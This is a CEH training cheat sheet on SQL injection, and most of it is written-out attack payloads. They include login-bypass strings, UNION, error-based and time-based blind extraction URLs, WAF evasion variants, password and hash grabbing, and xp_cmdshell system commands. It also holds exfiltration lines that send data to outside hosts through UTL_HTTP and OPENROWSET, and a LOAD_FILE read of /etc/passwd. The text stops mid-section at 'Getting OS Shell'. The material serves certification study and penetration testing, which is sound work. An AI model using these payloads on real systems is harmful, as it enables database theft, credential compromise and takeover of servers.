# CEH Module 15 — SQL Injection: Detailed Methodology Cheat Sheet

Source: Module 15_ SQL Injection.pdf
Module: SQL Injection (Module 15 of CEH v12/AI-enhanced edition)

---

## 1. SQL INJECTION CONCEPTS

### 1.1 What is SQL Injection?
SQL injection is a technique used to take advantage of unsanitized input vulnerabilities to pass SQL commands through a web application for execution by a backend database. Attackers inject malicious SQL queries into user input forms to gain unauthorized access to a database or retrieve information directly from the database. Such attacks are possible because of a flaw in web applications, not because of any issue with the database or the web server.

SQL commands used to perform operations on the database include INSERT, SELECT, UPDATE, and DELETE.

### 1.2 Impact of SQL Injection Attacks

| Attack Type | Description |
|-------------|-------------|
| **Authentication Bypass** | Attacker logs onto an application without providing a valid username and password, gaining administrative privileges |
| **Authorization Bypass** | Attacker alters authorization information stored in the database by exploiting an SQL injection vulnerability |
| **Information Disclosure** | Attacker obtains sensitive information stored in the database |
| **Compromised Data Integrity** | Attacker defaces a web page, inserts malicious content into web pages, or alters the contents of a database |
| **Compromised Availability of Data** | Attacker deletes database information, deletes logs or audit information stored in a database |
| **Remote Code Execution** | Attacker compromises the host OS |

### 1.3 Server-Side Technologies Prone to SQL Injection
ASP, ASP.NET, Cold Fusion, JSP, PHP, Python, Ruby on Rails. Relational databases: Microsoft SQL Server, Oracle, IBM DB2, MySQL.

### 1.4 Normal SQL Query vs SQL Injection Query

**Normal query:** `SELECT Count(*) FROM Users WHERE UserName='smith' AND Password='simpson';`

**SQL injection query (authentication bypass):**
- Username: `Blah' or 1=1 --`
- Password: `Pe***&4**`
- Resulting query: `SELECT Count(*) FROM Users WHERE UserName='Blah' or 1=1 --' AND Password='Pe***&4**';`
- The `--` comments out the password check, making the WHERE clause always true.

### 1.5 Vulnerable Web Application Example: BadProductList.aspx
The page allows filtering products using a textbox called `txtFilter`. Vulnerable query constructed dynamically from user-supplied input.

**Revealing user tables:**
`UNION SELECT id, name, '', 0 FROM sysobjects WHERE xtype ='U' --`

**Revealing usernames and passwords:**
`UNION SELECT 0, UserName, Password, 0 FROM Users --`

### 1.6 Example SQL Injection Attack Queries

| Example | Attacker SQL Query | SQL Query Executed |
|---------|-------------------|-------------------|
| Updating Table | `blah'; UPDATE jb-customers SET jb-email ='info@certifiedhacker.com' WHERE email ='jason@springfield.com; --` | `SELECT ... FROM members WHERE jb-email = 'blah'; UPDATE jb-customers SET jb-email ='jason@springfield.com; --';` |
| Adding New Records | `blah'; INSERT INTO jb-customers ('jb-email','jb-passwd','jb-login_id','jb-last_name') VALUES ('jason@springfield.com','hello','jason','jason springfield');--` | `SELECT ... FROM members WHERE email = 'blah'; INSERT INTO jb-customers (...) VALUES (...);--';` |
| Identifying Table Name | `blah' AND 1=(SELECT COUNT(*) FROM mytable); --` | `SELECT ... FROM table WHERE jb-email = 'blah' AND 1=(SELECT COUNT(*) FROM mytable); --';` |
| Deleting a Table | `blah'; DROP TABLE Creditcard; --` | `SELECT ... FROM members WHERE jb-email = 'blah'; DROP TABLE Creditcard; --';` |
| Returning More Data | `OR 1=1` | `SELECT * FROM User_Data WHERE Email_ID = 'blah' OR 1=1` |

---

## 2. TYPES OF SQL INJECTION

### 2.1 In-band SQL Injection
Attacker uses the same communication channel to perform the attack and retrieve results. Most common and easy-to-exploit types: error-based SQL injection and UNION SQL injection.

### 2.2 Blind/Inferential SQL Injection
Attacker has no error messages from the system. Sends malicious SQL queries and uses true/false results to determine database structure and data. No data is transmitted through the web application.

### 2.3 Out-of-Band SQL Injection
Attacker uses different communication channels (database email functionality or file writing/loading functions) to perform the attack and obtain results.

---

## 3. IN-BAND SQL INJECTION TECHNIQUES

### 3.1 Error-Based SQL Injection
Attacker intentionally inserts bad inputs causing the application to return database-level error messages, then reads those errors to find vulnerabilities and inject specifically designed SQL queries.

**Techniques:**
- **System Stored Procedure:** Malicious SQL executed in a stored procedure when user inputs are not sanitized.
  - Example: `Create procedure Login @user_name varchar(20), @password varchar(20) As Declare @query varchar(250) Set @query = ' Select 1 from usertable Where username = ' + @user_name + ' and password = ' + @password exec(@query) Go`
  - User input: `anyusername or 1=1' anypassword` → login with any password

- **Illegal/Logically Incorrect Query:** Inject incorrect queries to generate useful error messages.
  - Example: Username: `'Bob"` → Error: `"Incorrect Syntax near 'Bob'. Unclosed quotation mark after the character string '' AND Password='xxx''."`

- **UNION SQL Injection:** Uses UNION clause to append a malicious query.
  - Example: `SELECT Name, Phone, Address FROM Users WHERE Id=1 UNION ALL SELECT creditCardNumber,1,1 FROM CreditCardTable`
  - Test: add single quote (`'`) to end of `.php?id=` command; error message indicates vulnerability.

- **Tautology:** Uses conditional OR clause so WHERE clause is always true.
  - Example: `SELECT * FROM users WHERE name = '' OR '1'='1';`

- **End-of-Line Comment:** Uses line comments (`--`) to ignore the rest of the query.
  - Example: `SELECT * FROM members WHERE username = 'admin'--' AND password = 'password'`

- **In-line Comments:** Integrates multiple vulnerable inputs into a single query using `/* ... */` to bypass blacklisting, remove spaces, obfuscate, determine database versions.
  - Example: UserName = `Attacker', 1, /*` ; Password = `*/'mypwd`

- **Piggybacked Query (Stacked Queries):** Injects an additional malicious query using semicolon (`;`) as delimiter.
  - Example: `SELECT * FROM EMP WHERE EMP.EID = 1001 AND EMP.ENAME = 'Bob'; DROP TABLE DEPT;`

### 3.2 UNION SQL Injection Steps

1. **Determine number of columns** using ORDER BY:
   ```
   ORDER BY 10--
   ```
   Increment until error ("Unknown column '10' in 'order clause'").

2. **Determine column data types** using UNION SELECT with null/known values:
   ```
   UNION SELECT 1,null,null--
   ```

3. **Perform UNION SQL injection:**
   ```
   $id=1 UNION ALL SELECT creditCardNumber,1,1 FROM CreditCardTable
   ```

### 3.3 Error-Based SQL Injection: Extract Information (MSSQL)

| Target | URL/Command |
|--------|-------------|
| Extract Database Name | `http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int,(DB_NAME))--` |
| Extract 1st Database Table | `http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int,(select top 1 name from sysobjects where xtype=char(85)))--` |
| Extract 1st Table Column Name | `http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int, (select top 1 column_name from DBNAME.information_schema.columns where table_name='TABLE-NAME-1'))--` |
| Extract 1st Field of 1st Row | `http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int, (select top 1 COLUMN-NAME-1 from TABLE-NAME-1))--` |

### 3.4 UNION SQL Injection: Extract Information

| Target | URL/Command |
|--------|-------------|
| Extract Database Name | `http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,DB_NAME,3,4--` |
| Extract Database Tables | `http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,TABLE_NAME,3,4 from sysobjects where xtype=char(85)--` |
| Extract Table Column Names | `http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,column_name,3,4 from DB_NAME.information_schema.columns where table_name='EMPLOYEE_TABLE'--` |
| Extract 1st Field Data | `http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,COLUMN-NAME-1,3,4 from EMPLOYEE_NAME --` |

---

## 4. BLIND/INFERENTIAL SQL INJECTION

### 4.1 Blind SQL Injection: Boolean Exploitation (MySQL)

**Extract first character:**
```
/?id=1+AND+555=if(ord(mid((select+pass+from+users+limit+0,1),1,1))=97,555,777)
```
If the table "users" contains column "pass" and the first character is 97 ("a"), DBMS returns TRUE; otherwise FALSE.

**Extract second character:**
```
/?id=1+AND+555=if(ord(mid((select+pass+from+users+limit+0,1),2,1))=97,555,777)
```

### 4.2 Blind SQL Injection: Extract Database User (MSSQL Time-Based)

**Check username length:**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(USER)=1) WAITFOR DELAY '00:00:10'--
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(USER)=2) WAITFOR DELAY '00:00:10'--
```
Keep increasing LEN(USER) until DBMS returns TRUE.

**Check 1st character (A=97, B=98, C=99...):**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF(ASCII(lower(substring((USER),1,1)))=97) WAITFOR DELAY '00:00:10'--
http://www.certifiedhacker.com/page.aspx?id=1; IF(ASCII(lower(substring((USER),1,1)))=98) WAITFOR DELAY '00:00:10'--
```
Keep increasing ASCII value until DBMS returns TRUE.

**Check subsequent characters:** Repeat with `substring((USER),N,1)` where N = 2, 3, ...

### 4.3 Blind SQL Injection: Extract Database Name (MSSQL Time-Based)

```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(DB_NAME())=4) WAITFOR DELAY '00:00:10'--
http://www.certifiedhacker.com/page.aspx?id=1; IF(ASCII(lower(substring((DB_NAME()),1,1)))=97) WAITFOR DELAY '00:00:10'--
```
Database Name = ABCD (example)

**Extract 1st database table:**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(SELECT TOP 1 NAME from sysobjects where xtype='U')=3) WAITFOR DELAY '00:00:10'--
```
Table Name = EMP (example)

### 4.4 Blind SQL Injection: Extract Column Name (MSSQL Time-Based)

**Extract 1st table column name:**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(SELECT TOP 1 column_name from ABCD.information_schema.columns where table_name='EMP')=3) WAITFOR DELAY '00:00:10'--
```
Column Name = EID (example)

**Extract 2nd table column name:**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(SELECT TOP 1 column_name from ABCD.information_schema.columns where table_name='EMP' and column_name>'EID')=4) WAITFOR DELAY '00:00:10'--
```
Column Name = DEPT (example)

### 4.5 Blind SQL Injection: Extract Data from Rows (MSSQL Time-Based)

**Extract 1st field of 1st row:**
```
http://www.certifiedhacker.com/page.aspx?id=1; IF (LEN(SELECT TOP 1 EID from EMP)=3) WAITFOR DELAY '00:00:10'--
http://www.certifiedhacker.com/page.aspx?id=1; IF (ASCII(substring((SELECT TOP 1 EID from EMP),1,1))=106) WAITFOR DELAY '00:00:10'--
```
Field Data = JOE (example)

### 4.6 Time-Based Blind SQL Injection Commands

| Command | Syntax | Description |
|---------|--------|-------------|
| WAIT FOR DELAY | `WAITFOR DELAY '0:0:10'--` | Makes database wait for specified time (MSSQL) |
| BENCHMARK() | `BENCHMARK(howmanytimes, do this)` | Runs on MySQL Server |

### 4.7 Heavy Query Blind SQL Injection
Used when time delay functions are disabled. Retrieves massive data using multiple joins on system tables.

**Oracle heavy query:**
```
SELECT count(*) FROM all_users A, all_users B, all_users C
```
**Injected form:**
```
1 AND 1 < SELECT count(*) FROM all_users A, all_users B, all_users C
```

---

## 5. OUT-OF-BAND SQL INJECTION

Attacker uses different communication channels (database email, file writing/loading functions, DNS, HTTP requests) to perform the attack and obtain results.

**MSSQL xp_dirtree DNS exfiltration:**
```
DECLARE @hostname varchar(1024);
SELECT @hostname=(SELECT HOST_NAME())+'. appserver.example.com';
EXEC('master.dbo.xp_dirtree "\\'+@hostname+'\c$"');
```

**Oracle UTL_HTTP:**
```
http://www.example.com/product.php?id=10||UTL_HTTP.request('testerserver.com:80')||(SELECT user FROM DUAL)--
```
Netcat listener: `/home/tester/nc –nLp 80`

---

## 6. SQL INJECTION METHODOLOGY

### 6.1 Methodology Steps

| Step | Description |
|------|-------------|
| **1. Information Gathering & Vulnerability Detection** | Gather database info (name, version, users, privilege level, OS interaction); identify input fields; attempt injection to generate errors |
| **2. Launching SQL Injection Attacks** | Perform error-based, UNION-based, blind, stored procedure injection, etc. |
| **3. Compromising the Entire Target Network** | Advanced SQL injection: interact with OS, file system, network reconnaissance |

### 6.2 Information Gathering Steps
1. Check if the web application connects to a database server
2. List all input fields, hidden fields, and post requests whose values could be used for crafting an SQL query
3. Attempt to inject code into input fields to generate an error
4. Try to insert a string value where a number is expected
5. Use the UNION operator to combine result sets of two or more SELECT statements
6. Check detailed error messages to gain information

### 6.3 Identifying Data Entry Paths
Input gates: web form input fields, hidden fields, cookies. Tools: Tamper Dev, Burp Suite.

**Tamper Dev:** Intercepts and edits HTTP/HTTPS requests/responses; modifies requests as they go out, responses upon interception, triggers new requests.

**Burp Suite:** Inspects and modifies traffic between browser and target application; identifies SQL injection, XSS, and other vulnerabilities.

### 6.4 Extracting Information Through Error Messages

**Parameter Tampering:** Tamper with HTTP GET and POST requests to generate errors using Burp Suite or Tamper Chrome.
- Example: `http://certifiedhacker.com/download.php?id=car`, `id=horse`, `id=book`

**Determining Database Engine Type:** Generate ODBC errors showing DB engine type in driver information.

**Determining SELECT Query Structure:** Inject `' and '1' = '1` or `' and '1' = '2`; use `' group by columnnames having 1=1 --` to determine table and column names.

**Grouping Error:**
```
' group by columnnames having 1=1 --
```

**Type Mismatch:**
```
' union select 1,1,'text',1,1,1 --
' union select 1,1, bigint,1,1,1 --
```

**Blind Injection:**
```
'; if condition waitfor delay '0:0:5' --
'; union select if( condition , benchmark (100000, sha1('test')),'false' ),1,1,1,1;
```

### 6.5 SQL Injection Testing Strings (Cheat Sheet)
```
http://certifiedhacker.com/?parameter=123
http://certifiedhacker.com/?parameter=1'
http://certifiedhacker.com/?parameter=1'#
http://certifiedhacker.com/?parameter=1"
http://certifiedhacker.com/?parameter=1 AND 1=1--
http://certifiedhacker.com/?parameter=1'-
http://certifiedhacker.com/?parameter=1 AND 1=2--
http://certifiedhacker.com/?parameter=1'/*
http://certifiedhacker.com/?parameter=1' AND '1'='1
http://certifiedhacker.com/?parameter=1 order by 1000
```

### 6.6 Black Box Pen Testing Steps
1. **Detecting SQL Injection Issues:** Send single quotes, double quotes as input data
2. **Detecting Input Sanitization:** Use right square bracket (`]`) as input data
3. **Detecting Truncation Issues:** Send long strings of junk data
4. **Detecting SQL Modification:** Send long strings of single quote characters

### 6.7 Source Code Review
- **Static Code Analysis:** Detect vulnerabilities when code is not executing (Taint Analysis, Lexical Analysis, Data Flow Analysis)
- **Dynamic Code Analysis:** Analyze during code execution (prepare input data, run test program, gather parameters, analyze output)
- Tools: Veracode, SonarQube, PVS-Studio, Coverity Scan, Parasoft Jtest, CAST AIP, Klocwork

### 6.8 Testing for Blind SQL Injection (MySQL/MSSQL)
```
shop.com/items.php?id=101
shop.com/items.php?id=101 and 1=0   → FALSE result
shop.com/items.php?id=101 and 1=1   → TRUE result (original page returned)
```

---

## 7. LAUNCHING SQL INJECTION ATTACKS

### 7.1 Error-Based SQL Injection

**Extract Database Name:**
```
http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int,(DB_NAME))--
```

**Extract 1st Database Table:**
```
http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int,(select top 1 name from sysobjects where xtype=char(85)))--
```

**Extract 1st Table Column Name:**
```
http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int, (select top 1 column_name from DBNAME.information_schema.columns where table_name='TABLE-NAME-1'))--
```

**Extract 1st Field of 1st Row:**
```
http://www.certifiedhacker.com/page.aspx?id=1 or 1=convert(int, (select top 1 COLUMN-NAME-1 from TABLE-NAME-1))--
```

### 7.2 Stored Procedure Injection

**Example stored procedure:**
```
Create procedure user_login @username varchar(20), @passwd varchar(20) As
Declare @sqlstring varchar(250)
Set @sqlstring = 'Select 1 from users Where username = ' + @username + ' and passwd = ' + @passwd
exec(@sqlstring)
Go
```
**User input:** `anyusername or 1=1' anypassword`

**Example reporting stored procedure:**
```
Create procedure get_report @columnamelist varchar(7900) As Declare @sqlstring varchar(8000) Set @sqlstring = ' Select ' + @columnamelist + ' from ReportTable' exec(@sqlstring) Go
```
**User input:** `1 from users; update users set password = 'password'; select *`

### 7.3 UNION SQL Injection

**Check vulnerability:** Add tick (`'`) at end of `.php?id=` file; MySQL error indicates vulnerability.

**Extract Database Name:**
```
http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,DB_NAME,3,4--
```

**Extract Database Tables:**
```
http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,TABLE_NAME,3,4 from sysobjects where xtype=char(85)--
```

**Extract Table Column Names:**
```
http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,column_name,3,4 from DB_NAME.information_schema.columns where table_name='EMPLOYEE_TABLE'--
```

**Extract 1st Field Data:**
```
http://www.certifiedhacker.com/page.aspx?id=1 UNION SELECT ALL 1,COLUMN-NAME-1,3,4 from EMPLOYEE_NAME --
```

### 7.4 Bypass Website Logins Using SQL Injection

**Login bypass payloads:**
```
admin' --
admin' #
admin'/*
' or 1=1--
' or 1=1#
' or 1=1/*
') or '1'='1--
') or ('1'='1--
```

**Login as different user:**
```
' UNION SELECT 1,'anotheruser','doesnt matter', 1--
```

**Bypass MD5 hash check:**
```
Username: admin
Password: 1234 ' AND 1=0 UNION ALL SELECT 'admin','81dc9bdb52d04dc20036dbd8313ed055
```

### 7.5 Exporting a Value with Regular Expression Attack

**MySQL REGEXP (binary search on MD5/SHA-1 hashed passwords):**
```
index.php?id=2 and 1=(SELECT 1 FROM UserInfo WHERE Password REGEXP '^[a-f]' AND ID=2)
index.php?id=2 and 1=(SELECT 1 FROM UserInfo WHERE Password REGEXP '^[a-c]' AND ID=2)
index.php?id=2 and 1=(SELECT 1 FROM UserInfo WHERE Password REGEXP '^[d-f]' AND ID=2)
index.php?id=2 and 1=(SELECT 1 FROM UserInfo WHERE Password REGEXP '^[d-e]' AND ID=2)
index.php?id=2 and 1=(SELECT 1 FROM UserInfo WHERE Password REGEXP '^[d]' AND ID=2)
```

**MSSQL LIKE:**
```
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[a-f]%' AND ID=2)
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[0-9]%' AND ID=2)
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[0-4]%' AND ID=2)
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[5-9]%' AND ID=2)
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[5-7]%' AND ID=2)
default.aspx?id=2 AND 1=(SELECT 1 FROM UserInfo WHERE Password LIKE 'd[8]%' AND ID=2)
```

### 7.6 Double Blind SQL Injection
No direct feedback from the web application. Uses time-delay analysis with `benchmark()` and `sleep()`.

**Example:**
```
/?id=1+AND+if((ascii(lower(substring((select password from user limit 0,1),0,1))))=97,1,benchmark(2000000,md5(now())))
```

### 7.7 Out-of-Band Exploitation (Blind SQL Injection)
Uses DBMS functions to perform out-of-band connection and provide results as part of request to attacker's server.

**Oracle example:**
```
http://www.example.com/product.php?id=10||UTL_HTTP.request('testerserver.com:80')||(SELECT user FROM DUAL)--
```
Netcat listener: `/home/tester/nc –nLp 80`

### 7.8 Second-Order SQL Injection

**Sequence of actions:**
1. Attacker submits crafted input in HTTP request
2. Application saves input in database and gives response
3. Attacker submits another request
4. Web application processes second request using first input stored in database and executes SQL injection query
5. Results returned to attacker

### 7.9 Bypass Firewall/WAF to Perform SQL Injection

**Normalization Method:**
```
/?id=1/*union*/union/*select*/select+1,2,3/*
```

**HPP Technique (HTTP Parameter Pollution):**
```
/?id=1;select+1&id=2,3+from+users+where+id=1--
```

**HPF Technique (HTTP Parameter Fragmentation):**
```
/?a=1+union/*&b=*/select+1,2
/?a=1+union/*&b=*/select+1,pass/*&c=*/ from+users--
```

**Blind SQL Injection WAF Bypass:**
```
/?id=1+OR+0x50=0x50
/?id=1+and+ascii(lower(mid((select+pwd+from+users+limit+1,1),1,1)))=74
```
Logical requests: `and 1`, `and 1=1`, `and 2<3`, `and 'a'='a'`, `and 'a'<>'b'`, `and 3<=2`

**Signature Bypass:**
```
/?id=1+union+(select+1,2+from+users)
/?id=1+union+(select+'xz'from+xxx)
/?id=(1)union(select(1),mid(hash,1,32)from(users))
/?id=1+union+(select'1',concat(login,hash)from+users)
/?id=(1)union(((((((select(1),hex(hash)from(users))))))))
/?id=xx(1)or(0x50=0x50)
```

**Buffer Overflow Method:**
```
http:// www.certifiedhacker.com//index.php?page_id=15+and+(select 1)=(Select 0xAA[..(add about 1200 "A")..])+/*!uNIOn*/+/*!SeLECt*/+1,2,3,4….
?page_id=null%0A/**//*!50000%55nIOn*//*yoyu*/all/**/%0A/*!%53eLEct*/%0A/*nnaa*/+1,2,3,4…
```

**CRLF Technique:**
```
http://www.certifiedhacker.com/info.php?id=1+%0A%0Dunion%0A%0D+%0A%0Dselect%0A%0D+1,2,3,4,5--
```

**Integration Method:**
```
www.certifiedhacker.com/index.php?page_id=21+and+(select 1)=(Select 0xAA[..(add about 1200 "A")..])+/*!uNIOn*/+/*!SeLECt*/+1,2,3,4,5…
id=10/ *!UnIoN*/+SeLeCT+1,2,concat(/*!table_name*/)+FrOM /*information_schema*/.tables /*!WHERE */+/*!TaBlE_ScHeMa*/+like+database()---
? id=766+/*!UNION*/+/*!SELECT*/+1, GrOUp_COnCaT(COLUMN_NAME), 3,4,5+FROM+/*!INFORMATION_SCHEMA*/.COLUMNS+WHERE+TABLE_NAME=0x5573657273 —
```

**JSON-based SQL Injection:**
```
{"user": "                 ' --","pass": "irrelevant"}
```
Resulting query: `SELECT * FROM users WHERE username = '                       ' --' AND password = 'irrelevant';`

### 7.10 Insert a New User and Update Password

**Insert new user:**
```
SELECT * FROM Users WHERE Email_ID = 'Alice@xyz.com'; INSERT INTO Users (Email_ID, User_Name, Password) VALUES ('Clark@mymail.com','Clark','MyPassword');--';
```

**Update password (email change for password reset):**
```
SELECT * FROM Users WHERE Email_ID = 'Alice@xyz.com'; UPDATE Users SET Email_ID = 'Clark@mymail.com' WHERE Email_ID ='Alice@xyz.com';
```

---

## 8. ADVANCED SQL INJECTION

### 8.1 Database, Table, and Column Enumeration

**Identify User Level Privilege:**
```
user or current_user, session_user, system_user
' and 1 in (select user ) --
'; if user ='dbo' waitfor delay '0:0:5 '--
' union select if( user() like 'root@%', benchmark(50000,sha1('test')),'false' );
```

**Enumerate user defined tables:**
```
' and 1 in (select min(name) from sysobjects where xtype = 'U' and name >'.') –
```

**Column Enumeration in DB:**
- MSSQL: `SELECT name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = 'tablename')` / `sp_columns tablename`
- MySQL: `show columns from tablename`
- Oracle: `SELECT * FROM all_tab_columns WHERE table_name='tablename'`
- DB2: `SELECT * FROM syscat.columns WHERE tabname= 'tablename'`
- PostgreSQL: `SELECT attnum,attname from pg_class, pg_attribute WHERE relname='tablename' AND pg_class.oid=attrelid AND attnum > 0`

**Discover DB Structure:**
```
' group by columnnames having 1=1 --
' union select sum(columnname ) from tablename --
```

### 8.2 Advanced Enumeration

**Database objects table:**
| Oracle | MS Access | MySQL | MSSQL Server |
|--------|-----------|-------|--------------|
| SYS.USER_OBJECTS | MSysAccessObjects | mysql.user | sys.objects |
| SYS.USER_TABLES | MSysACEs | mysql.db | sys.columns |
| SYS.USER_VIEWS | MSysObjects | mysql.tables_priv | sys.types |
| SYS.ALL_TABLES | MSysQueries | | sys.databases |
| SYS.USER_TAB_COLUMNS | MSysRelationships | | |

**Tables and columns enumeration in one query (MSSQL):**
```
' union select 0, sys.objects.name + ': ' + sys.columns.name + ': ' + sys.types.name, 1, 1, '1', 1, 1, 1, 1, 1 from sys.objects, sys.columns, sys.types where sys.objects.xtype = 'U' AND sys.objects.id = sys.columns.id AND sys.columns.xtype = sys.types.xtype --
```

**Database enumeration (MSSQL):**
```
' and 1 in (select min(name) from master.dbo.sys.databases where name >'.' ) --
' and 1 in (select min(filename) from master.dbo.sys.databases where filename >'.' ) –
```

### 8.3 Features of Different DBMS

| Feature | MySQL | MSSQL | Oracle | DB2 | PostgreSQL | MS Access |
|---------|-------|-------|--------|-----|------------|-----------|
| String Concatenation | `concat(,)` / `concat_ws(delim,)` | `' '+' '` | `' '||' ` | `' '||' ` | `' '||' ` | `" "+" "` |
| Comments | `--, /* */ and #` | `-- and /* */` | `No */` | `--` | `-- and /* */` | |
| Request Union | `union` | `union and ;` | `union` | `union` | `union` | `union and ;` |
| Sub-requests | Yes | Yes | No | Yes | Yes | Yes |
| Stored Procedures | Yes | Yes | Yes | Yes | Yes | Yes |
| Information Schema | Yes | Yes | Yes | Yes | Yes | Yes |

**Examples:**
- MySQL: `SELECT * from table where id = 1 union select 1,2,3`
- PostgreSQL: `SELECT * from table where id = 1; select 1,2,3`
- Oracle: `SELECT * from table where id = 1 union select null,null,null from sys.dual`

### 8.4 Creating Database Accounts

| DBMS | Command |
|------|---------|
| MSSQL | `exec sp_addlogin 'victor', 'Pass123'` / `exec sp_addsrvrolemember 'victor', 'sysadmin'` |
| Oracle | `CREATE USER victor IDENTIFIED BY Pass123 TEMPORARY TABLESPACE temp DEFAULT TABLESPACE users; GRANT CONNECT TO victor; GRANT RESOURCE TO victor;` |
| MS Access | `CREATE USER victor IDENTIFIED BY 'Pass123'` |
| MySQL | `INSERT INTO mysql.user (user, host, password) VALUES ('victor', 'localhost', PASSWORD('Pass123'))` |

### 8.5 Password Grabbing

**MSSQL password grabbing:**
```
begin declare @var varchar(8000)
set @var=':'
select @var=@var+' '+login+'/'+password+' ' from users where login>@var
select @var as var into temp
end; --
' and 1 in (select var from temp) --
' ; drop table temp --
```

**Grabbing SQL Server Hashes:**
```
SELECT password FROM sys.syslogins
SELECT name, password FROM sys.syslogins
```
**Extracting hashes through error messages:**
```
' and 1 in (select x from temp) --
' and 1 in (select substring (x, 256, 256) from temp) --
' and 1 in (select substring (x, 512, 256) from temp) --
' drop table temp --
```

### 8.6 Transfer Database to Attacker's Machine (MSSQL OPENROWSET)

```
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;', 'select * from mydatabase..hacked_sysdatabases')
select * from sys.sysdatabases --
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;', 'select * from mydatabase..hacked_sysdatabases')
select * from sys.sysobjects --
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;','select * from mydatabase..hacked_syscolumns')
select * from sys.syscolumns --
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;','select * from mydatabase..table1')
select * from database..table1 --
'; insert into OPENROWSET('SQLoledb','uid=sa;pwd=Pass123;Network=DBMSSOCN;Address=myIP,80;','select * from mydatabase..table2')
select * from database..table2 --
```

### 8.7 Interacting with the Operating System

**MSSQL OS Interaction:**
```
'; exec master..xp_cmdshell 'ipconfig > test.txt' --
'; CREATE TABLE tmp (txt varchar(8000)); BULK INSERT tmp FROM 'test.txt' --
'; begin declare @data varchar(8000) ; set @data='| ' ; select @data=@data+txt+' | ' from tmp where txt<@data ; select @data as x into temp end --
' and 1 in (select substring(x,1,256) from temp) --
'; declare @var sysname; set @var = 'del test.txt'; EXEC master..xp_cmdshell @var; drop table temp; drop table tmp --
```

**MySQL OS Interaction:**
```
CREATE FUNCTION sys_exec RETURNS int SONAME 'libudffmwgj.dll';
CREATE FUNCTION sys_eval RETURNS string SONAME 'libudffmwgj.dll';
```

**Enable xp_cmdshell (MSSQL):**
```
EXEC sp_configure 'xp_cmdshell', 1 GO RECONFIGURE GO
```

### 8.8 Interacting with the File System (MySQL)

**LOAD_FILE():**
```
NULL UNION ALL SELECT LOAD_FILE('/etc/passwd')/*
```

**INTO OUTFILE():**
Dumps query results into a file; can then run system commands via `$_GET` global.

### 8.9 Network Reconnaissance Using SQL Injection

**Retrieve server name and configuration:**
```
' and 1 in (select @@servername ) --
' and 1 in (select srvname from sys.sysservers ) --
```

**Network reconnaissance via xp_cmdshell:**
```
Ipconfig/all, tracert myIP, arp –a, nbtstat –c, netstat –ano, route print
'; exec master..xp_cmdshell 'nslookup a.com MyIP' --
'; exec master..xp_cmdshell 'ping 10.0.0.75' --
'; select * from OPENROWSET( 'SQLoledb', 'uid=sa; pwd=Pass123; Network=DBMSSOCN; Address=10.0.0.75,80;', 'select * from table')
```

**Full network reconnaissance query:**
```
'; declare @var varchar(256); set @var = ' del test.txt && arp -a >> test.txt && ipconfig /all >> test.txt && nbtstat -c >> test.txt && netstat -ano >> test.txt && route print >> test.txt && tracert -w 10 -h 10 google.com >> test.txt'; EXEC master..xp_cmdshell @var --
'; CREATE TABLE tmp (txt varchar(8000)); BULK INSERT tmp FROM 'test.txt' --
'; begin declare @data varchar(8000) ; set @data=': ' ; select @data=@data+txt+' | ' from tmp where txt<@data ; select @data as x into temp end --
' and 1 in (select substring(x,1,255) from temp) --
'; declare @var sysname; set @var = 'del test.txt'; EXEC master..xp_cmdshell @var; drop table temp; drop table tmp --
```

### 8.10 Finding and Bypassing Admin Panel

**Google dorks to find admin panel:**
```
inurl:"adminlogin.aspx"
inurl:"admin/index.php"
inurl:"administrator.php"
inurl:"administrator.asp"
inurl:"/admin/"
inurl:"login.asp"
inurl:"/admin/login.php"
inurl:"login.aspx"
inurl:"login.php"
inurl:"admin/index.html"
inurl:"adminlogin.php"
```

**Admin login bypass payloads:**
```
1'or'1'='1   (username and password)
' or 1=1 --
1'or'1'='1
admin'--
" or 0=0 --
or 0=0 --
' or 0=0 #
" or 0=0 #
or 0=0 #
' or 'x'='x
" or "x"="x
') or ('x'='x
' or 1=1--
" or 1=1--
or 1=1--
```

### 8.11 PL/SQL Exploitation (Oracle)

**Exploiting Quotes:**
```
EXEC Validate_UserPassword ('Bob', 'x' OR ''1'=''1');
```
Result: `SELECT 1 FROM User_Details WHERE UserName = 'Bob' AND Password = 'x' OR '1'='1';`

**Exploitation by Truncation:**
```
EXEC Validate_UserPassword ('Bob'--', '');
```
Result: `SELECT 1 FROM User_Details WHERE UserName = 'Bob'-- AND Password='';`

### 8.12 Creating Server Backdoors using SQL Injection

**Getting OS Shell:**
